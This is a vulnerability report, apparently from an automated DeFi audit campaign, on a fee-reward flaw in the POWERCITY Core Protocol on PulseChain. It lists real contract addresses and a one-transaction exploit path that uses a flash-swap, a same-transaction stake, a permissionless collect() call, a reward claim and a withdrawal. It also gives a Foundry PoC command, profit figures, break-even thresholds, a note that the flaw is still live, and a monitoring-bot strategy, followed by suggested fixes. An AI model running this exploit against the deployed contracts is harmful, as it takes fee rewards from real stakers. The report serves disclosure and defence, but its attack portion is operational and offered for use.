# POWER.CITY Core Protocol — permissionless `collect()` + no-lock stake enables flash-swap JIT capture of fee rewards

- **Protocol:** POWERCITY Core Protocol (PulseChain, chain id 369)
- **Target slug:** `powercity-core-protocol` (queue rank 1921, wave 39, agent 12)
- **Primary track:** `farm-leverage` (Farm)
- **Verdict / confidence:** `EXTRACTABLE` / `HIGH`
- **No EX number assigned** (parent assigns campaign EX IDs from EX-01)

## Addresses

| Role | Address |
|---|---|
| Core Staker (verified source, target) | `0xa42BadB71271e9A460ED93C501308ECaab770c37` |
| WATT token (only Staker can mint) | `0xDfdc2836FD2E63Bba9f0eE07901aD465Bff4DE71` |
| PulseX WPLS/WATT pair (flash-swap source; token0 WPLS `0xA107...`, token1 WATT) | `0x956f097E055Fa16Aad35c339E17ACcbF42782DE6` |
| Permissionless fee collector aggregator | `0xc66E6c80273de9596651CD953c0221FbaFA190Aa` (`CollectorHelper`) |
| Collectors in `collectorList` | `0x8675eaBB535EC019aA9afF550e77b15B36c3027b`, `0xf7f49CfC7c7935bd4aaA22706213C7AAB52aC98C`, `0xc4D601506911539965184A6503bA641ae7A6b2D0`, `0xa3A135E74ecc79eD66e5dA1f28d2A682C5823979`, `0x3030B7C418b85F5dF538E325557B7C4886aA1042` |
| Separate HEX/HEXDC reward distributor invoked in collect path | `0x6845ad29fd28c0783d1167e48f17762f91e1e489` |
| Deployer | `0xD88f0e2a405fF24009Aa75417DeEbB7428D4D6a0` (EOA) |
| Operator | `0x7aaCD6CCBD3EBA71B8078B0C2429fa4c8F2d080D` (2-of-4 Gnosis Safe v1.3.0, no modules) |

## Root cause

1. `Collector.distributeFees()` and `CollectorHelper.collect()` are **public/unrestricted**:
   - `CollectorHelper.collect()` loops over `collectorList` and calls `Collector(collector).distributeFees()` (verified source at `0xc66E6c80...`).
   - Each `Collector` sends its held reward tokens (1/3 split to `0x28d16BFC...` where configured; remainder) into `CORE.distributeReward(token, amount)`.
2. `Staker.distributeReward(rewardAsset, rewardAmount)` immediately credits the entire amount to the current `ampShares`:
   ```solidity
   _rewardDistributed[rewardAsset] += rewardAmount;
   _rewardIndex[rewardAsset] += (rewardAmount * _BASE) / ampShares;
   ```
   There is no reward-stream duration, no snapshot, no cooldown, and no minimum stake time.
3. `Staker.createStakeWithWatt()` / `createStakeWithLp()` and `Staker.withdraw()` have **no lock**; a stake can be opened and closed in the same transaction. `ampBalance` is immediately active for reward index accounting.
4. Consequences: anyone can front-run a fee-collection/distribution (or trigger `collect()` themselves once collectors hold fees) with a transient stake that inflates `ampShares`, receive a large fraction of the entire distribution, then withdraw the stake and reclaim the principal in the same transaction. The flash-swap facility of the WPLS/WATT pair (`swap`, 0.29% fee) provides same-transaction WATT principal for the stake; the attacker only needs the small WATT flash fee as working capital.

The same defect also lets an attacker who simply holds WATT/LP capture fees that accrued to existing stakers, without any timing dependency on the operator: `CollectorHelper.collect()` is itself permissionless. An attacker bot only needs to wait until pending fees in collectors exceed the flash-fee break-even (~$292 at 2026-12-28 prices/90%-of-pair-reserve borrow), or sandwich the operator's periodic `collect()` transaction.

## Exploit path (one transaction)

```
attacker contract:
  pair.swap(amount0Out=0, amount1Out=0.9*reserveWATT, to=attackerContract, data=hex"01")
  -> uniswapV2Call:
       1. WATT.approve(Staker, max)
       2. id = Staker.createStakeWithWatt(borrowedWATT, attackerContract)
          // ampValue = sqrt(2e18*(wattReserve+borrowedWATT)) - ampSupply
          // attacker temporarily owns a large ampShares fraction
       3. CollectorHelper.collect()             // PERMISSIONLESS
          -> collectors distribute accrued PLSX/PXDC/HEX/HEXDC/...
          -> Staker.distributeReward(asset, amount)
          -> _rewardIndex[asset] += amount*1e18/ampShares
       4. Staker.claimAllRewards(id)            // attacker claims inflated share
       5. Staker.withdraw(id)                   // principal WATT returned
       6. WATT.transfer(pair, owed = ceil(borrowed*10000/9971)) // repay + 0.29% fee
```

No privileged role, signature, KYC, whitelist, or victim approval is involved. The attacker needs only the flash fee in WATT (or borrow fee WATT from a second source / hold it) and gas.

## PoC and exact numbers

- **PoC test:** `research/campaigns/remaining-defi-categories/waves/wave_39/work/powercity-core-protocol/fuzz/test/PowerCityJitPoC.t.sol`
- **Fork block:** `28074945` (PulseChain), one block before a real `CollectorHelper.collect()` transaction `0x6be09f6ec7272cc6bbc302968fbb478e899f19aa0c7d2ca65ffcc590ac903050` at block `28074946`.
- **Local log:** `research/campaigns/remaining-defi-categories/waves/wave_39/work/powercity-core-protocol/evidence/poc_local.log` — 2/2 PASS.
- **Reproduce:**
  ```bash
  cd research/campaigns/remaining-defi-categories/waves/wave_39/work/powercity-core-protocol/fuzz
  forge test --hardfork cancun \
    --match-test "test_attack_jit_captures_pending_fees|test_control_collect_without_stake_pays_existing_stakers" -vv
  ```
  (`--hardfork cancun` or `shanghai` is required in local Foundry because the fork EVM rejected PUSH0 in the verified CollectorHelper bytecode with `NotActivated` by default.)

### State before attack (block 28074945)

| Quantity | Value |
|---|---:|
| Pair reserve0 (WPLS) | 758,493,949.9345058 WPLS |
| Pair reserve1 (WATT) | 300,417,024.7565105 WATT |
| Staker `wattReserve()` | 3,376,087,450.3326287 WATT |
| Staker `ampSupply()` | 82,171,618,583,701,134,471,942 |
| Staker `ampShares()` | 70,129,709,584,169,707,716,117 |
| PoC borrow (90% of reserve1) | 270,375,322.2808595 WATT |
| Flash-swap repayment (`ceil(borrow*10000/9971)`) | 271,161,691.1852968 WATT |
| Flash fee | 786,368.9044373607 WATT |

At block 28074946 the real collect distributed: 328,312,871.469 PLSX, 54.7176 PXDC, 23,719.4477 HEX, 9.0863 HEXDC (about **$1,114** at 2026-12-28 prices).

### Attacker result (fork at block 28074945)

| Asset | Captured by attacker | Approx USD (price in test) |
|---|---:|---:|
| PLSX | 14,442,692.140178733064337934 | $44.82 |
| PXDC | 2.407063745514898945 | $2.57 |
| HEXDC | 0.39969729 (8-dec) | $0.43 |
| HEX | 1,043.43358461 (8-dec) | $1.22 |
| **Total rewards** | | **$49.04** |
| Flash fee paid | 786,368.9044373607 WATT | **$13.70** (WATT $1.7418e-5) |
| **Net profit** | | **+$35.34** |

Using the in-pair spot ratio for WATT/PLS instead of the reported WATT USD price lowers the fee cost to ~$9.93 and raises net profit to ~$39.11. The control test (calling `collect()` without staking) leaves the attacker with zero reward tokens, confirming the gain comes from the temporary amp-share inflation.

### Break-even / trigger

With the same 90%-of-reserve flash swap, the attacker captures ~4.4% of that block's rewards for a fixed flash fee of ~786k WATT (~$10–$14). Break-even distribution size is approximately **$230–$320**; the strategy becomes profitable for larger accruals. Historically, the protocol made **1,975** `RewardDistribution` transactions (5,633 logs) totalling ~$160k (at current prices), of which **121 txs exceeded $260** (15 events >$1,100; largest ~$3,984). A bot can monitor collectors and trigger `collect()` inside the flash-swap callback whenever accrued fees clear the threshold.

At the current snapshot block `28419668`, collector token balances were zero (last real collect was block 28348758), so no immediate profit is available at that exact block; the vulnerability is live and repeatable on the next fee accrual. `/collect()` remains public and the collectors remain in `CollectorHelper.collectorList`.

## Economics / risk notes

- **Capital:** only the flash fee in WATT is at risk (or use a lower-fee flash lender / own WATT; the principal WATT is returned by `withdraw` before repayment). No capital lockup, no slippage on the WATT principal (single-sided flash swap fee only), no bridging.
- **Gates:** timing/fee-accrual (pending collector fees must exceed ~$230–$320 for the 90%-reserve WATT flash swap to be net positive); flash-swap availability in the WPLS/WATT pair (both reserves are live); WATT price hypothesis (fee value vs reward token prices, see prices captured in test).
- **Current deployment caveat:** reward distribution timing is controlled operationally by the collector accrual and by anyone calling `collect()`; current collector balances can be zero between fee sweeps. The attacker can also sandwich the operator's regular collect call, so the gate is only that fees accrue.
- **Non-extractable edge found separately:** after any withdrawal that leaves `wattReserve == floor(ampSupply^2 / 2e18)`, `createStakeWithLp` for an LP amount whose `lpToWattEquivalent` floors to 0 reverts in `wattToAmp(0)` due to underflow (`test_postWithdrawDustLpUnderflow`). This is a low-severity dust-deposit liveness bug only; it moves no value and does not affect exits or non-dust stakes.

## Suggested fixes

1. Replace immediate reward crediting with a time-weighted emission or snapshot/checkpoint mechanism (e.g., reward index update only after time-weighted stake duration; minimum stake/unbonding delay before rewards accrue; or distribute over a reward period with `rewardPerToken` streaming).
2. Require a non-zero minimum stake duration / checkpoint at least one block (or epoch) before a stake becomes eligible for distributions, so same-transaction JIT staking cannot capture shares.
3. Protect `CollectorHelper.collect()` / `Collector.distributeFees()` with a keeper role or batch distribution at a predictable cadence, or distribute collected fees pro-rata to a prior snapshot of `ampShares` (Merkle/checkpoint).
4. Add a minimum `wattEquivalent` check in `lpToAmp` / `createStakeWithLp` to avoid the `wattToAmp(0)` underflow after withdrawals.

## Falsifier (what would overturn this positive)

A demonstration that at/after the fee accrual, `CollectorHelper.collect()` is not callable by an arbitrary caller, or that a stake created and withdrawn in the same transaction cannot claim a share of `distributeReward` (e.g., reward index not updated using post-stake `ampShares`, or distribution is time-locked to pre-stake balances). The PoC directly contradicts this on the deployed code and real historical state; the positive finding remains valid.
